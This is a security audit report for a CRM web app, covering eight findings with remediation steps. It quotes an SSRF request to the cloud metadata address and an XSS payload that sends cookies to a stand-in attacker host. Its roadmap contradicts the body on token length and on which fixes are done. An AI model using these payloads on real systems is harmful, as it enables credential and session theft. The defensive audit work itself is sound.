# Security Audit Report — Tong Tji Customer Care CRM (`tta-crm`)

**Audit Date:** October 30, 2026  
**Last Updated:** October 30, 2026  
**Auditor:** Automated Deep Security Analysis  
**Application:** Tong Tji Customer Care CRM (`tta-crm`)  
**Scope:** Source Code, Authentication, Authorization (RBAC), WebSockets, Webhooks, Object Storage, API Endpoints, and Session Management.

---

## 1. Executive Summary & Risk Matrix

A comprehensive static and architectural security audit was conducted across the `tta-crm` repository. The application exhibits commendable defense-in-depth foundations in several areas:
* Use of **parameterized Prisma ORM queries** preventing SQL Injection.
* **Timing-safe cryptographic comparisons** (`crypto.timingSafeEqual`) for password and token checks.
* **Strict RFC 4515 LDAP escaping** preventing LDAP Injection.
* **Server-side authorization guards** on Server Actions and Route Handlers.

Critical and high vulnerabilities identified during the initial assessment are being resolved iteratively. Below is the live tracking status of all findings:

### Vulnerability Summary Table

| Finding ID | Severity | Category | Vulnerability Summary | Location | Status |
|---|---|---|---|---|---|
| **SEC-01** | 🔴 **CRITICAL** | SSRF | Unrestricted Server-Side Request Forgery on Media Preview Route | [`app/api/conversations/media/preview/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/conversations/media/preview/route.ts) | ✅ **RESOLVED** |
| **SEC-02** | 🔴 **CRITICAL** | Stored XSS | Raw Unsanitized HTML Rendering in Chat Streams via `dangerouslySetInnerHTML` | [`src/modules/conversations/components/ChatMessageItem.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/ChatMessageItem.tsx) & [`CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx) | ✅ **RESOLVED** |
| **SEC-03** | 🟠 **HIGH** | Broken Access Control | Unauthenticated WebSocket Topic Subscription on `/ws` | [`server.mjs`](file:///d:/TongTji/Project/tta-crm/server.mjs) & [`server/realtime-auth.mjs`](file:///d:/TongTji/Project/tta-crm/server/realtime-auth.mjs) | ✅ **RESOLVED** |
| **SEC-04** | 🟠 **HIGH** | Authentication Bypass | Webhook Signature Verification Bypass for HOME and Unconditional Fallback for Qontak | [`app/api/webhooks/home/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/webhooks/home/route.ts) & [`webhook.service.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/webhook/services/webhook.service.ts) | ✅ **RESOLVED** |
| **SEC-05** | 🟡 **MEDIUM** | Cryptographic Weakness | Low Entropy (40-bit / 10-hex chars) on Customer Session Tokens | [`conversation.repository.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/repositories/conversation.repository.ts#L64) | ✅ **RESOLVED** |
| **SEC-06** | 🟡 **MEDIUM** | Insecure Defaults | Hardcoded Fallback Secrets for `SESSION_SECRET` in Production | [`src/lib/env.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/env.ts#L10) & [`src/lib/auth.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/auth.ts#L10) | ✅ **RESOLVED** |
| **SEC-07** | 🟡 **MEDIUM** | TLS Verification | Disabled TLS Certificate Verification (`rejectUnauthorized: false`) in LDAP Client | [`src/lib/ldap.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/ldap.ts#L84-L109) | ✅ **RESOLVED** |
| **SEC-08** | 🔵 **LOW / INFO** | Rate Limiting | Missing Rate Limiting on Login, Webhook, and File Upload Endpoints | Global (`app/api/*`, `authService`) | ⏳ **OPEN** |

---

## 2. Detailed Findings & Remediation

### 🔴 SEC-01: Unrestricted Server-Side Request Forgery (SSRF) in Media Preview

* **Vulnerability Type:** Server-Side Request Forgery (CWE-918)
* **Affected File:** [`app/api/conversations/media/preview/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/conversations/media/preview/route.ts)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  The `GET /api/conversations/media/preview` route previously accepted a `url` query parameter without requiring user authentication. If provided, the server executed an unconstrained `fetch(urlParam)` and streamed the raw upstream response back to the client.
* **Attack Scenario:**
  An unauthenticated remote attacker could query internal endpoints and cloud metadata services:
  ```http
  GET /api/conversations/media/preview?url=http://169.254.169.254/latest/meta-data/iam/security-credentials/ HTTP/1.1
  GET /api/conversations/media/preview?url=http://127.0.0.1:6379/ HTTP/1.1
  ```
  This allowed exfiltration of AWS IAM instance credentials, internal Redis data, and private intranet resources.
* **Remediation & Resolution Details:**
  1. **Removed Arbitrary Fetch:** Deleted the external `fetch(urlParam)` fallback completely.
  2. **Strict Key Prefix & Traversal Validation:** Rejects any request where `targetKey` contains `..`, `//`, or does not start with `conversations/`.
  3. **SVG Download Enforcement:** SVGs are forced to download via `Content-Disposition: attachment` to prevent SVG-embedded JavaScript execution.
  4. **Defense-in-Depth Headers:** Added `X-Content-Type-Options: nosniff`, `Content-Security-Policy: default-src 'none'; style-src 'unsafe-inline'; sandbox`, and `X-Frame-Options: DENY`.
  5. **Verified:** Tested in [`tests/security-critical.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-critical.test.ts).

---

### 🔴 SEC-02: Stored Cross-Site Scripting (XSS) in Chat Streams

* **Vulnerability Type:** Stored Cross-Site Scripting (CWE-79)
* **Affected Files:**
  * [`src/modules/conversations/components/ChatMessageItem.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/ChatMessageItem.tsx)
  * [`src/modules/conversations/components/CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx)
  * [`src/modules/conversations/components/CustomerTncModal.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerTncModal.tsx)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  When a message contained HTML-like syntax, the application previously rendered it directly to the DOM using `dangerouslySetInnerHTML={{ __html: message.content }}` without HTML sanitization.
* **Attack Scenario:**
  A customer or attacker in web chat could send malicious payloads:
  ```html
  <img src="x" onerror="fetch('https://attacker.site/log?c=' + document.cookie)">
  ```
  When an agent viewed the Live Chat workspace, the script executed in the agent's browser, enabling session hijacking, CSRF, or exfiltration of sensitive customer and ticket data.
* **Remediation & Resolution Details:**
  1. **Centralized Sanitizer:** Created [`src/lib/sanitize.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/sanitize.ts) powered by `isomorphic-dompurify`.
  2. **Strict Allowlist:** Configured safe tags (`p`, `strong`, `em`, `u`, `code`, `pre`, `ul`, `ol`, `li`, `a`, `span`, `blockquote`, headings) and permitted attributes (`href`, `target`, `rel`, `class`, `title`).
  3. **Forbid Vectors:** Strips `<script>`, `<iframe>`, `<object>`, `<embed>`, `<svg>`, `<style>`, and all `on*` event handlers (`onerror`, `onload`, `onclick`). Neutralizes `javascript:` URIs.
  4. **Component Updates:** Applied `sanitizeHtml` across `ChatMessageItem.tsx`, `CustomerChatView.tsx`, and `CustomerTncModal.tsx`.
  5. **Verified:** Tested in [`tests/security-critical.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-critical.test.ts).

---

### 🟠 SEC-03: Broken Access Control on WebSocket Subscriptions

* **Vulnerability Type:** Broken Object Level Authorization (CWE-285, CWE-862)
* **Affected Files:**
  * [`server.mjs`](file:///d:/TongTji/Project/tta-crm/server.mjs)
  * [`server/realtime-auth.mjs`](file:///d:/TongTji/Project/tta-crm/server/realtime-auth.mjs)
  * [`src/realtime/client.ts`](file:///d:/TongTji/Project/tta-crm/src/realtime/client.ts)
  * [`src/modules/conversations/components/CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  Previously, any connected socket—including anonymous ones without an agent JWT—could send `{ action: "subscribe", scope: "..." }` and be added to any topic set (`conversations:list`, `tickets:list`, `session:<id>`), intercepting live messages and internal data without authorization.
* **Attack Scenario:**
  An unauthorized external actor could open a WebSocket connection to `wss://crm.tongtji.com/ws` and subscribe to `conversations:list` or `session:123`, listening to live customer chats, messages, and agent status broadcasts in real time.
* **Remediation & Resolution Details:**
  1. **Scope Authorization Guard (`server/realtime-auth.mjs`):**
     * **Agent-Only Scopes** (`conversations:list`, `tickets:list`, `forms:templates`, `dashboard:metrics`): Restricted strictly to authenticated agent sessions (`ws.user`).
     * **User-Specific Scope** (`user:<userId>`): Restricted strictly to matching authenticated `userId`.
     * **Customer Session Scope** (`session:<sessionId>`): Allowed for agents, but for public/customer sockets, verified against Prisma to confirm the `sessionToken` matches the room associated with `sessionId`.
  2. **Real-time Client Token Propagation:**
     * Updated [`src/realtime/client.ts`](file:///d:/TongTji/Project/tta-crm/src/realtime/client.ts) to accept optional `token` in `subscribe(scope, listener, token)` and retain it across reconnects.
     * Updated [`CustomerChatView.tsx`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/components/CustomerChatView.tsx) to pass the customer room token when subscribing to `session:${sessionId}`.
  3. **Standard Error Frames:** Unauthorized subscription attempts receive standard error messages (`{ type: "error", message: "...", code: "UNAUTHORIZED_SCOPE" }`) and are not added to topic sets.
  4. **Verified:** Tested in [`tests/security-high.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-high.test.ts).

---

### 🟠 SEC-04: Signature Verification Bypass on External Webhooks

* **Vulnerability Type:** Authentication Bypass (CWE-287)
* **Affected Files:**
  * [`app/api/webhooks/home/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/webhooks/home/route.ts)
  * [`src/modules/webhook/services/webhook.service.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/webhook/services/webhook.service.ts)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  * **HOME Work Order Webhook:** Previously checked `if (webhookSecret && signature)`. If an attacker sent a POST request with **no signature header** (`x-home-signature` omitted), the verification was bypassed completely!
  * **Qontak Webhook:** Previously returned `true` if `QONTAK_WEBHOOK_TOKEN` was unset in `.env`, allowing public unauthenticated requests in all environments.
* **Attack Scenario:**
  An attacker could spoof status updates for HOME Work Orders to mark tickets as `Resolved` or `Closed`, or trigger automated opening replies by hitting `/api/webhooks/home` with no signature headers.
* **Remediation & Resolution Details:**
  1. **Mandatory HOME Webhook Signature:**
     * In [`app/api/webhooks/home/route.ts`](file:///d:/TongTji/Project/tta-crm/app/api/webhooks/home/route.ts), required signature verification unconditionally whenever `HOME_WEBHOOK_SECRET` is set or in production environments.
     * Requests lacking `x-home-signature` or carrying invalid HMAC SHA-256 signatures are immediately rejected with HTTP 401 Unauthorized.
     * If `HOME_WEBHOOK_SECRET` is missing in production, returns HTTP 500 configuration error instead of bypassing auth.
  2. **Strict Qontak Webhook Callback Token:**
     * In [`src/modules/webhook/services/webhook.service.ts`](file:///d:/TongTji/Project/tta-crm/src/modules/webhook/services/webhook.service.ts), enforced fail-closed behavior in production if `QONTAK_WEBHOOK_TOKEN` is unset or blank.
  3. **Verified:** Tested in [`tests/security-high.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-high.test.ts).

---

### 🟡 SEC-05: Low Entropy on Customer Web-Chat Session Tokens

* **Vulnerability Type:** Insecure Randomness & Token Enumeration (CWE-330)
* **Affected File:** [`src/modules/conversations/repositories/conversation.repository.ts#L64`](file:///d:/TongTji/Project/tta-crm/src/modules/conversations/repositories/conversation.repository.ts#L64)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  Customer room access tokens were previously generated as 5 random bytes:
  ```typescript
  let sessionToken = crypto.randomBytes(5).toString("hex"); // 10 hex characters
  ```
  $16^{10} = 2^{40} \approx 1.09 \times 10^{12}$ combinations. Because these tokens do not expire and serve as the bearer credential for customer web-chat links, 40 bits was prone to distributed enumeration.
* **Remediation & Resolution Details:**
  1. Updated token generator to `crypto.randomBytes(8).toString("hex")` (16 hexadecimal characters).
  2. Per user preference to keep web-chat links concise, 8 bytes ($2^{64} \approx 1.84 \times 10^{19}$ combinations) delivers over $16.7\text{ million}$ times stronger resistance against brute-force enumeration attacks while preserving short URLs (`/c/3a4f89b1c2e04d7f`).
  3. **Verified:** Tested in [`tests/security-medium.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-medium.test.ts).

---

### 🟡 SEC-06: Insecure Default Fallback for `SESSION_SECRET`

* **Vulnerability Type:** Hardcoded Cryptographic Key (CWE-798)
* **Affected Files:**
  * [`src/lib/env.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/env.ts)
  * [`src/lib/auth.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/auth.ts)
  * [`server.mjs`](file:///d:/TongTji/Project/tta-crm/server.mjs)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  If `SESSION_SECRET` was unset or blank in `.env`, the system fell back to a public static string:
  `"dev-session-secret-change-in-production"` or `"tta-crm-super-secret-default-key-32chars"`.
* **Attack Scenario:**
  If an administrator deployed without setting `SESSION_SECRET`, an attacker could forge valid HS256 JWT tokens containing `userId: 1` and `role: "super_admin"`, obtaining complete administrative takeover.
* **Remediation & Resolution Details:**
  1. **Strict Zod Super-Refine in `src/lib/env.ts`:** Added `.superRefine` on `envSchema` requiring `SESSION_SECRET` to be $\ge 32$ characters and rejecting known default placeholder strings when `NODE_ENV === "production"`.
  2. **Fail-Fast Auth Guard in `src/lib/auth.ts`:** `getSessionSecret()` throws a fatal error if insecure or default secret is detected in production.
  3. **Fail-Fast Realtime Guard in `server.mjs`:** WebSocket server aborts startup immediately (`process.exit(1)`) if default secret is detected in production.
  4. **Verified:** Tested in [`tests/security-medium.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-medium.test.ts).

---

### 🟡 SEC-07: Disabled TLS Certificate Validation in LDAP Client

* **Vulnerability Type:** Improper Certificate Validation (CWE-295)
* **Affected Files:**
  * [`src/lib/env.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/env.ts)
  * [`src/config/ldap.ts`](file:///d:/TongTji/Project/tta-crm/src/config/ldap.ts)
  * [`src/lib/ldap.ts`](file:///d:/TongTji/Project/tta-crm/src/lib/ldap.ts)
* **Status:** ✅ **RESOLVED** (October 30, 2026)
* **Mechanics:**
  The LDAP client options hardcoded `rejectUnauthorized: false` for LDAPS (`createLdapClient`) and `startTLS` (both admin bind and user bind operations).
* **Attack Scenario:**
  On a corporate network (LAN), an attacker performing ARP spoofing or MITM could present self-signed certificates and harvest user Active Directory / OpenLDAP credentials during authentication binds.
* **Remediation & Resolution Details:**
  1. Declared `LDAP_REJECT_UNAUTHORIZED` in `src/lib/env.ts` with a default of `true`, documented in `.env.example`.
  2. Integrated `rejectUnauthorized` into `LdapConnectionConfig` in `src/config/ldap.ts`.
  3. Updated `createLdapClient` and both `startTLS` calls in `src/lib/ldap.ts` to enforce `rejectUnauthorized: config.rejectUnauthorized ?? true`.
  4. **Verified:** Tested in [`tests/security-medium.test.ts`](file:///d:/TongTji/Project/tta-crm/tests/security-medium.test.ts).

---

### 🔵 SEC-08: Absence of Rate Limiting on Public Endpoints

* **Vulnerability Type:** Uncontrolled Resource Consumption (CWE-400 / CWE-799)
* **Affected Endpoints:**
  * Agent Login: `/login` (via `authService.authenticate`)
  * Web-chat entry: `/c/[token]`
  * Media upload: `/api/conversations/upload`
* **Status:** ⏳ **OPEN**
* **Mechanics:**
  The application currently has no IP-based or account-based rate limiter.
* **Attack Scenario:**
  * Password brute-forcing against the `admin` account.
  * Distributed DoS or storage exhaustion by repeatedly uploading 10MB files to the private S3 bucket.
* **Remediation:**
  Integrate Redis-based rate limiting (e.g. using `ioredis` sliding window or token bucket algorithm) on public-facing endpoints.

---

## 3. Positive Security Controls (*Codebase Strengths*)

1. **SQL Injection Resistance:** No raw query methods (`$queryRawUnsafe`) are utilized in business logic. All database persistence goes through Prisma ORM using safe parameterized queries.
2. **RFC 4515 LDAP Injection Prevention:** User inputs passed into LDAP search filters are sanitized through `escapeLdapFilter()`, neutralizing characters such as `*`, `(`, `)`, `\`, and null bytes.
3. **Robust Password Hashing:** Node.js native `crypto.scrypt` with random 16-byte salts and `crypto.timingSafeEqual` prevents timing side-channel attacks during authentication.
4. **Server-Side Authorization Boundary:** Every Server Action explicitly validates `hasPermission(session.userId, ...)` on the server prior to performing mutations.
5. **Real-time Scope Authorization:** WebSocket subscriptions are verified by user role and customer token before admitting connections to data streams.

---

## 4. Remediation Roadmap

```mermaid
flowchart TD
    subgraph Phase1["Phase 1: Critical & High Hotfixes (Completed)"]
        F1["SEC-01: Remove SSRF fallback in media/preview [RESOLVED]"]:::done
        F2["SEC-02: Sanitize HTML chat messages with DOMPurify [RESOLVED]"]:::done
        F3["SEC-04: Fix signature check bypass in HOME webhook [RESOLVED]"]:::done
        F4["SEC-03: Scope authorization in WebSocket server.mjs [RESOLVED]"]:::done
    end

    subgraph Phase2["Phase 2: Authentication & Cryptography (Next)"]
        F5["SEC-05: Increase sessionToken entropy to 16 bytes"]
        F6["SEC-06: Strict production enforcement for SESSION_SECRET"]
    end

    subgraph Phase3["Phase 3: Hardening & Infrastructure (Week 1)"]
        F7["SEC-07: Enable TLS verification in LDAP"]
        F8["SEC-08: Add Redis rate limiting for auth & upload endpoints"]
    end

    Phase1 --> Phase2 --> Phase3

    classDef done fill:#dcfce7,stroke:#16a34a,stroke-width:2px,color:#14532d;
```
